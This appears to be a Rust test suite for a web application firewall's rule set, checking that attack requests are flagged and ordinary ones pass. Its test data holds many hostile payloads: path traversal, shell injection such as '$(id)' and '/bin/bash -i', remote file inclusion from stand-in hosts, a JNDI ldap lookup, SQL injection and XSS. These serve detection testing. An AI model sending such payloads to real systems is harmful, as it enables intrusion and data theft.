use super::*;

fn request(method: &str, uri: &str, headers: &[(&str, &str)]) -> Request<()> {
    let mut builder = Request::builder().method(method).uri(uri);
    for (name, value) in headers {
        builder = builder.header(*name, *value);
    }
    builder.body(()).expect("request")
}

const BROWSER: &str = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36";

fn score(uri: &str, body: Option<(&str, &str)>, paranoia: u8) -> Outcome {
    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    let mut headers = vec![
        ("user-agent", BROWSER),
        (
            "accept",
            "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        ),
        ("accept-language", "en-US,en;q=0.5"),
        (
            "cookie",
            "session=eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2ln; theme=dark",
        ),
        ("referer", "https://shop.example/products?page=2"),
    ];
    if let Some((kind, _)) = body {
        headers.push(("content-type", kind));
    }
    let req = request("POST", uri, &headers);
    let mut values = head_values(&req);
    if let Some((kind, text)) = body {
        let kind = if kind.contains("json") {
            BodyKind::Json
        } else {
            BodyKind::Form
        };
        push_body(&mut values, &kind, text.as_bytes(), true);
    }
    let config = CrsConfig {
        mode: CrsMode::Enforce,
        paranoia,
        ..CrsConfig::default()
    };
    rules.evaluate(&values, &config, req.uri().path())
}

#[test]
fn every_bundled_rule_compiles() {
    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    assert!(rules.skipped.is_empty(), "{:?}", rules.skipped);
    assert!(rules.len() >= 35, "{}", rules.len());
}

type Body = Option<(&'static str, &'static str)>;

/// Each attack names the rule that has to catch it, as the CRS regression tests do.
#[test]
fn the_regression_corpus_is_caught_by_its_rule() {
    let corpus: &[(u32, &str, Body)] = &[
        (920270, "/q?a=%00", None),
        (920440, "/backup/site.sql", None),
        (930100, "/static/..%2f..%2fetc/passwd", None),
        (930110, "/view?file=../../etc/hosts", None),
        (930120, "/view?file=%2fetc%2fpasswd", None),
        (930120, "/download?f=....//....//.git/config", None),
        (931100, "/load?url=http://192.0.2.10/shell.txt", None),
        (931120, "/load?url=https://evil.example/x.txt%3F", None),
        (932100, "/ping?host=127.0.0.1%3Bcat%20/etc/hosts", None),
        (932130, "/run?cmd=%24(id)", None),
        (932160, "/run?cmd=/bin/bash%20-i", None),
        (933100, "/c?x=%3C%3Fphp%20echo%201%3B", None),
        (
            933130,
            "/c?x=php://filter/convert.base64-encode/resource=index",
            None,
        ),
        (933160, "/c?x=system(%27id%27)", None),
        (934100, "/n?x=require('child_process').exec('id')", None),
        (934130, "/n?__proto__[admin]=1", None),
        (934180, "/t?name={{self.__class__}}", None),
        (941100, "/s?q=%3Cscript%3Ealert(1)%3C/script%3E", None),
        (941110, "/s?q=%3Cscript%20src=//x%3E", None),
        (941130, "/s?q=data:text/html;base64,PHNjcmlwdD4=", None),
        (941160, "/s?q=%3Csvg/onload=alert(1)%3E", None),
        (941180, "/s?q=document.cookie", None),
        (941210, "/s?q=jav%09ascript:alert(1)", None),
        (942100, "/p?id=1%27%20OR%20%271%27=%271", None),
        (942130, "/p?id=x%27%20or%20a=a", None),
        (942140, "/p?id=1%20from%20information_schema.tables", None),
        (942160, "/p?id=1%20and%20sleep(5)", None),
        (942190, "/p?id=1%20union%20all%20select%20null", None),
        (
            942270,
            "/p?id=1%20union%20select%20name%20from%20users",
            None,
        ),
        (944100, "/j?x=java.lang.Runtime", None),
        (944150, "/j?x=%24%7Bjndi:ldap://x/a%7D", None),
        (
            942100,
            "/login",
            Some((
                "application/x-www-form-urlencoded",
                "user=admin%27--&pass=x",
            )),
        ),
        (
            941110,
            "/api/comment",
            Some((
                "application/json",
                r#"{"post":{"text":"<script>alert(1)</script>"}}"#,
            )),
        ),
        (
            934130,
            "/api/user",
            Some(("application/json", r#"{"__proto__":{"admin":true}}"#)),
        ),
    ];
    for (rule, uri, body) in corpus {
        let outcome = score(uri, *body, 1);
        assert!(
            outcome.rules.contains(rule),
            "{rule} missed {uri} {body:?}: {outcome:?}"
        );
        assert!(outcome.score >= 5, "{uri}");
    }
}

#[test]
fn normal_requests_score_nothing() {
    let normal: &[(&str, Body)] = &[
        ("/", None),
        ("/products?page=2&sort=price-asc&q=red+shoes", None),
        ("/search?q=O%27Brien%20and%20sons&lang=en", None),
        ("/search?q=select%20a%20gift%20for%20dad", None),
        ("/blog/2024/11/how-to-union-two-sets-in-python", None),
        ("/assets/app.min.js?v=3.2.1", None),
        ("/img/logo.png", None),
        ("/account/orders/1234?tab=details", None),
        ("/redirect?next=%2Faccount%2Fsettings", None),
        ("/maps?ll=52.2297,21.0122&z=12", None),
        ("/feed.xml", None),
        ("/docs/api/v1/users/{id}", None),
        (
            "/login",
            Some((
                "application/x-www-form-urlencoded",
                "username=jan.kowalski%40example.com&password=Tr0ub4dor%263&remember=on",
            )),
        ),
        (
            "/checkout",
            Some((
                "application/x-www-form-urlencoded",
                "name=Anne-Marie+O%27Neil&street=12+Main+St.&zip=00-950&note=Please+ring+twice%21",
            )),
        ),
        (
            "/api/orders",
            Some((
                "application/json",
                r#"{"sku":"A-100","qty":2,"gift":true,"note":"Happy birthday, Tom! :)","tags":["red","xl"]}"#,
            )),
        ),
        (
            "/api/profile",
            Some((
                "application/json",
                r#"{"bio":"I like C# and SQL; select-ing data is my job.","site":"https://example.org/me"}"#,
            )),
        ),
    ];
    for (uri, body) in normal {
        let outcome = score(uri, *body, 1);
        assert_eq!(outcome.score, 0, "{uri} {body:?}: {outcome:?}");
    }
}

#[test]
fn paranoia_exclusions_and_thresholds_decide() {
    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    let req = request("GET", "/s?q=%22onmouseover=x", &[]);
    let values = head_values(&req);
    let mut config = CrsConfig {
        mode: CrsMode::Enforce,
        ..CrsConfig::default()
    };
    assert!(
        !rules
            .evaluate(&values, &config, "/s")
            .rules
            .contains(&941120),
        "paranoia 2 only"
    );
    config.paranoia = 2;
    assert!(
        rules
            .evaluate(&values, &config, "/s")
            .rules
            .contains(&941120)
    );
    config.exclusions.push(crate::config::CrsExclusion {
        rules: "941000-941999".into(),
        path: Some("/s".into()),
    });
    assert!(
        !rules
            .evaluate(&values, &config, "/s")
            .rules
            .iter()
            .any(|id| (941000..942000).contains(id))
    );
    let outcome = Outcome {
        score: 5,
        rules: vec![1],
        message: String::new(),
    };
    config.inbound_threshold = 10;
    assert!(!judge("d", &config, &outcome, "/"));
    config.inbound_threshold = 5;
    assert!(judge("d", &config, &outcome, "/"));
    config.mode = CrsMode::Log;
    assert!(
        !judge("d", &config, &outcome, "/"),
        "log mode refuses nothing"
    );
}

#[test]
fn values_keep_their_decoding_and_lossy_names() {
    let flat = |values: &[Value<'_>]| -> Vec<(Variable, Option<String>, Vec<u8>)> {
        values
            .iter()
            .map(|v| {
                (
                    v.variable,
                    v.key.as_deref().map(str::to_owned),
                    v.bytes.to_vec(),
                )
            })
            .collect()
    };
    let req = request(
        "GET",
        "/a%2Fb+c?n%FFame=v+1&plain=x&=e&k&%41=%zz",
        &[("x-h", "1")],
    );
    let mut values = head_values(&req);
    push_body(&mut values, &BodyKind::Form, b"f%20=1+2&g", true);
    let names = |name: &str| {
        (
            Variable::ArgsNames,
            Some(name.to_owned()),
            name.as_bytes().to_vec(),
        )
    };
    let arg = |name: &str, value: &[u8]| (Variable::Args, Some(name.to_owned()), value.to_vec());
    assert_eq!(
        flat(&values),
        vec![
            (
                Variable::RequestUri,
                None,
                b"/a%2Fb+c?n%FFame=v+1&plain=x&=e&k&%41=%zz".to_vec()
            ),
            (Variable::RequestFilename, None, b"/a/b c".to_vec()),
            names("n\u{FFFD}ame"),
            arg("n\u{FFFD}ame", b"v 1"),
            names("plain"),
            arg("plain", b"x"),
            names(""),
            arg("", b"e"),
            names("k"),
            arg("k", b""),
            names("A"),
            arg("A", b"%zz"),
            (
                Variable::RequestHeaders,
                Some("x-h".to_owned()),
                b"1".to_vec()
            ),
            names("f "),
            arg("f ", b"1 2"),
            names("g"),
            arg("g", b""),
            (Variable::RequestBody, None, b"f%20=1+2&g".to_vec()),
        ]
    );
}

#[test]
fn exclusions_remove_exactly_the_rules_they_cover() {
    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    let exclusion = |rules: &str, path: Option<&str>| crate::config::CrsExclusion {
        rules: rules.into(),
        path: path.map(Into::into),
    };
    let exclusions = vec![
        exclusion("930120", None),
        exclusion(" 932100 - 932199 ", None),
        exclusion("941000-941999", Some("/s")),
        exclusion("942100-942999", Some("/nowhere")),
        exclusion("9-1", None),
        exclusion("bogus", None),
        exclusion("933100-933100", Some("/c")),
    ];
    let mut removed = 0;
    for uri in [
        "/view?file=%2fetc%2fpasswd",
        "/ping?host=127.0.0.1%3Bcat%20/etc/hosts",
        "/run?cmd=%24(id)",
        "/s?q=%22onmouseover=x",
        "/s?q=%3Cscript%3Ealert(1)%3C/script%3E",
        "/c?x=%3C%3Fphp%20echo%201%3B",
        "/q?id=1%27%20union%20select%201,2--",
    ] {
        let req = request("GET", uri, &[]);
        let values = head_values(&req);
        let path = req.uri().path();
        let mut config = CrsConfig {
            mode: CrsMode::Enforce,
            paranoia: 2,
            ..CrsConfig::default()
        };
        let all = rules.evaluate(&values, &config, path);
        config.exclusions.clone_from(&exclusions);
        let kept = rules.evaluate(&values, &config, path);
        let expected: Vec<u32> = all
            .rules
            .iter()
            .copied()
            .filter(|id| !exclusions.iter().any(|e| e.covers(*id, path)))
            .collect();
        assert_eq!(kept.rules, expected, "{uri}");
        removed += all.rules.len() - kept.rules.len();
    }
    assert!(removed > 0);
}

fn score_body(uri: &str, kind: &str, body: &[u8], whole: bool) -> Outcome {
    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    let req = request("POST", uri, &[("content-type", kind)]);
    let kind = body_kind(&req).expect("an inspected type");
    score_with_body(&rules, &CrsConfig::default(), &req, &kind, body, whole)
}

#[test]
fn padding_nesting_and_odd_json_hide_no_argument() {
    let json = "application/json";
    let form = "application/x-www-form-urlencoded";
    let attack = "' or 1=1-- -";
    let padded_query = format!("/x?{}", "a&".repeat(600));
    let deep = format!(r#"{}"{attack}"{}"#, r#"{"a":"#.repeat(200), "}".repeat(200));
    let long = format!("q={}{attack}", "a".repeat(20_000));
    let many = format!(r#"{{"l":[{}"x"],"q":"{attack}"}}"#, r#""x","#.repeat(5_000));
    let cut = format!(r#"{{"q":"{attack}","pad":"aaaa"#);
    let part =
        format!("--b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n{attack}\r\n--b--\r\n");
    for (uri, kind, body, whole) in [
        (padded_query.as_str(), form, "q=' or 1=1-- -", true),
        ("/x", form, &long, true),
        ("/x", json, &deep, true),
        ("/x", json, &many, true),
        ("/x", json, &cut, false),
        ("/x", json, r#"{"n":1e999,"q":"' or 1=1-- -"}"#, true),
        ("/x", json, r#"{"n":"\ud800","q":"' or 1=1-- -"}"#, true),
        ("/x", json, r#"{"q":"' or 1=1-- -","q":"b"}"#, true),
        ("/x", "multipart/form-data; boundary=b", &part, true),
        ("/x", "application/json, x", r#"{"q":"' or 1=1-- -"}"#, true),
    ] {
        let outcome = score_body(uri, kind, body.as_bytes(), whole);
        assert!(outcome.score >= 5, "{kind} {:.60}: {outcome:?}", body);
        assert!(!outcome.rules.contains(&UNREADABLE_BODY_ID), "{body:.60}");
    }
}

#[test]
fn only_a_body_that_is_not_json_at_all_is_unreadable() {
    let json = "application/json";
    for body in ["{'q':'x'}", "q=1", r#"{"q":"x"#] {
        let outcome = score_body("/x", json, body.as_bytes(), true);
        assert_eq!(outcome.rules, [UNREADABLE_BODY_ID], "{body}");
        assert_eq!(outcome.score, 5);
    }
    let rows = format!(
        "[{}{{}}]",
        r#"{"id":17,"name":"Anna O'Neil","ok":true},"#.repeat(3_000)
    );
    for body in [
        "",
        " \r\n",
        "null",
        "\u{feff}{\"a\":1}",
        "{\"a\":\"line\nbreak\"}",
        r#"{"index":{}}
{"title":"Zażółć \ud83d"}
"#,
        &rows,
    ] {
        let outcome = score_body("/x", json, body.as_bytes(), true);
        assert_eq!(outcome.score, 0, "{body:.60}: {outcome:?}");
    }
    let upload = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.php\"\r\n\r\n<?php system('id'); ' or 1=1-- -\r\n--b\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nMy holiday\r\n--b--\r\n";
    let outcome = score_body(
        "/x",
        "multipart/form-data; boundary=b",
        upload.as_bytes(),
        true,
    );
    assert_eq!(outcome.score, 0, "a file is data: {outcome:?}");

    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    let config = CrsConfig {
        exclusions: vec![crate::config::CrsExclusion {
            rules: "200002".into(),
            path: Some("/x".into()),
        }],
        ..CrsConfig::default()
    };
    let refused = |uri: &str| {
        let req = request("POST", uri, &[]);
        score_with_body(&rules, &config, &req, &BodyKind::Json, b"q=1", true)
            .rules
            .contains(&UNREADABLE_BODY_ID)
    };
    assert!(!refused("/x"));
    assert!(refused("/x/%2e%2e/y"), "an exclusion needs both paths");
}

#[test]
fn a_long_name_over_a_long_list_is_not_copied_for_each_element() {
    let body = format!(
        r#"{{"{}":[{}"1"]}}"#,
        "n".repeat(126_000),
        r#""1","#.repeat(600)
    );
    let nested = format!(
        r#"{{"{}":{{{}"z":1}}}}"#,
        "n".repeat(60_000),
        (0..5_000)
            .map(|n| format!(r#""k{n}":"v","#))
            .collect::<String>()
    );
    for body in [body, nested] {
        let mut values = Vec::new();
        assert!(push_json(&mut values, body.as_bytes(), true));
        let held: usize = values
            .iter()
            .map(|value| value.bytes.len() + value.key.as_deref().map_or(0, str::len))
            .sum();
        assert!(held < 4 << 20, "{held}");
        assert!(values.len() < 1_100, "{}", values.len());
    }
}

#[test]
fn a_comment_mark_hides_nothing_from_a_rule_that_reads_past_comments() {
    for attack in [
        "/x?q=%2F*%27%3Bsystem(%27id%27)%3B%2F%2F",
        "/x?q=%2F*%27%3Bsystem(%27id%27)%3B%2F%2F*%2F",
        "/x?q=system%2F**%2F(%27id%27)",
    ] {
        assert!(score(attack, None, 1).rules.contains(&933_160), "{attack}");
    }
    assert!(score("/x?q=%2F*+a+note+*%2F", None, 1).rules.is_empty());
}

#[test]
fn padding_in_the_request_head_hides_nothing() {
    let rules = Ruleset::compile(BUNDLED, BUNDLED_VERSION);
    let hits = |uri: &str, header: &str| {
        let req = request(
            "GET",
            uri,
            &[
                ("user-agent", BROWSER),
                ("accept", "*/*"),
                ("x-test", header),
            ],
        );
        let config = CrsConfig {
            mode: CrsMode::Enforce,
            ..CrsConfig::default()
        };
        rules
            .evaluate(&head_values(&req), &config, req.uri().path())
            .rules
    };
    let padding = "a".repeat(17_000);
    assert!(hits("/", &format!("{padding}${{jndi:ldap://x/a}}")).contains(&944_150));
    assert!(!hits("/", &padding).contains(&944_150));
    assert!(hits(&format!("/{padding}/.git/config"), "x").contains(&930_120));
}
